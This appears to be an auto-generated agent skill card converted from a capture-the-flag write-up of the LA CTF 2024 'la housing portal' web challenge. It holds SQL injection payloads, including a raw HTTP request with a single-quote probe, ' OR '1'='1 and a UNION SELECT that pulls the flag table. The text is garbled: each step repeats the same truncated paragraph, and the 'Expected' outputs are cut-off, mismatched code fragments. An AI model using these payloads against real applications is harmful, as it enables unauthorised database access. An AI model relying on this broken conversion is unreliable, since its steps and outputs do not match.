---
id: challenge-la-housing-portal-adc26b
name: la housing portal
description: Solved by: @f0o_f0o 344 solves / 265 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [la housing portal, sql_injection, la ctf 2024, housing, portal]
tools: [burpsuite, python, file, dig]
artifacts: [.zip, .gif, .sqlite]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ac27c2e57588
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# la housing portal

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ac27c2e57588.json` (`TECH-9211E26D14042C08`)
**Source validation:** `imported`

## When to use

- la housing portal
- sql_injection
- LA CTF 2024

## Steps

### 1. Enumeration

Index page: In here, we can submit a form that gets a match with other people: Burp Suite HTTP history: When we click the "Get Matches!" button, it'll send a POST request to /submit with parameter name name, guests, neatness, sleep, and awake. There's not much we can do in here. Let's dig through this web application's source code! In this challenge, we can download a file: After reading a little bit of the source code, we have the following findings: serv_zip/app.py, POST method route /: When l

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/la-housing-portal)-[2024.02.19|10:51:55(HKT)]
└> file serv.zip
serv.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/la-housing-portal)-[2024.02.19|10:51:57(HKT)]
└> unzip serv.zip
Archive:  serv.zip
   creating: serv_zip/
  inflating: serv_zip/data.sql
  inflating: serv_zip/Dockerfile
   creating: serv_zip/static/
  inflating: serv_zip/static/weewoo.gif
  inflating: serv_zip/app.py
   creating: serv_zip/templates/
  inflating: serv_zip/templates/index.html
  inflating: serv_zip/templates/results.html
  inflating: serv_zip/templates/hacker.html
  inflating: serv_zip/data.sqlite
```

**Expected:** import sqlite3 from flask import Flask, render_template, request app = Flask(__name__) [...] @app.route("/submit", methods=["POST"]) def search_roommates(): data = request.form.copy() if len(data) > 6: return "Invalid form data", 422 for k, v in list(data.items()): if v == 'na': data.pop(k) if (len(k) > 10 or len(v) > 50) and k != "name": return "Invalid form data", 422 if "--" in k or "--" in v or "/*" in k or "/*" in v: return render_template("hacker.html") name = data.pop("name") roommates = 

### 2. Enumeration (command 2)

Index page: In here, we can submit a form that gets a match with other people: Burp Suite HTTP history: When we click the "Get Matches!" button, it'll send a POST request to /submit with parameter name name, guests, neatness, sleep, and awake. There's not much we can do in here. Let's dig through this web application's source code! In this challenge, we can download a file: After reading a little bit of the source code, we have the following findings: serv_zip/app.py, POST method route /: When l Documented artifact: select * from users where {} LIMIT 25 WHERE name = 'siunam' AND guests = 'No guests at all' AND neatness = 'Messy is ok' AND sleep = '2am-4am' AND awake = 'noon-2pm';

**Expected:** import sqlite3 from flask import Flask, render_template, request app = Flask(__name__) [...] @app.route("/submit", methods=["POST"]) def search_roommates(): data = request.form.copy() if len(data) > 6: return "Invalid form data", 422 for k, v in list(data.items()): if v == 'na': data.pop(k) if (len(k) > 10 or len(v) > 50) and k != "name": return "Invalid form data", 422 if "--" in k or "--" in v or "/*" in k or "/*" in v: return render_template("hacker.html") name = data.pop("name") roommates = 

### 3. Exploitation

To do so, we first test the SQL injection vulnerability by using a single quote (') in one of those parameters: As expected, it respond us with HTTP status 500 Internal Server Error, which means it's really vulnerable to SQL injection. Then, to overcome the comment filter, we can just leave the single quote open, like this: Nice! It doesn't respond HTTP status 500 Internal Server Error, and we got all the matches! However, in order to get the flag from table flag, we need to leverage something e Documented artifact: POST /submit HTTP/2 Host: la-housing.chall.lac.tf Content-Type: application/x-www-form-urlencoded name=siunam&guests=No+guests+at+all&neatness=Messy+is+ok&sleep=2am-4am&awake='

**Expected:** [...] CREATE TABLE IF NOT EXISTS "users" ( id integer not null constraint users_pk primary key autoincrement, name TEXT, guests TEXT, neatness text, sleep TEXT not null, awake text ); [...]

### 4. Exploitation (command 2)

To do so, we first test the SQL injection vulnerability by using a single quote (') in one of those parameters: As expected, it respond us with HTTP status 500 Internal Server Error, which means it's really vulnerable to SQL injection. Then, to overcome the comment filter, we can just leave the single quote open, like this: Nice! It doesn't respond HTTP status 500 Internal Server Error, and we got all the matches! However, in order to get the flag from table flag, we need to leverage something e Documented artifact: ' OR '1'='1

**Expected:** [...] CREATE TABLE IF NOT EXISTS "users" ( id integer not null constraint users_pk primary key autoincrement, name TEXT, guests TEXT, neatness text, sleep TEXT not null, awake text ); [...]

### 5. Exploitation (command 3)

To do so, we first test the SQL injection vulnerability by using a single quote (') in one of those parameters: As expected, it respond us with HTTP status 500 Internal Server Error, which means it's really vulnerable to SQL injection. Then, to overcome the comment filter, we can just leave the single quote open, like this: Nice! It doesn't respond HTTP status 500 Internal Server Error, and we got all the matches! However, in order to get the flag from table flag, we need to leverage something e Documented artifact: ' UNION SELECT NULL,NULL,NULL,NULL,NULL,flag FROM flag

**Expected:** [...] CREATE TABLE IF NOT EXISTS "users" ( id integer not null constraint users_pk primary key autoincrement, name TEXT, guests TEXT, neatness text, sleep TEXT not null, awake text ); [...]

## Placeholders to review

`HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
